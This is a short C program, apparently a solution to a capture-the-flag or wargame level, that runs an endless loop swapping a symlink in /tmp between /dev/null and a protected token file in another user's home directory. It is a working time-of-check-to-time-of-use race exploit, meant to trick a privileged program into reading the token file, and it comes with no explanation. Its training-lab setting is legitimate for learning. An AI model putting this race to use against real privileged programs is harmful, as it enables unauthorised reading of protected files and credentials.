#include <unistd.h>
int main ()
{
        while(1)
        {
                unlink("/tmp/link");
                symlink("/dev/null", "/tmp/link");

                unlink("/tmp/link");
                symlink("/home/user/level10/token", "/tmp/link");

        }
        return 0;
}
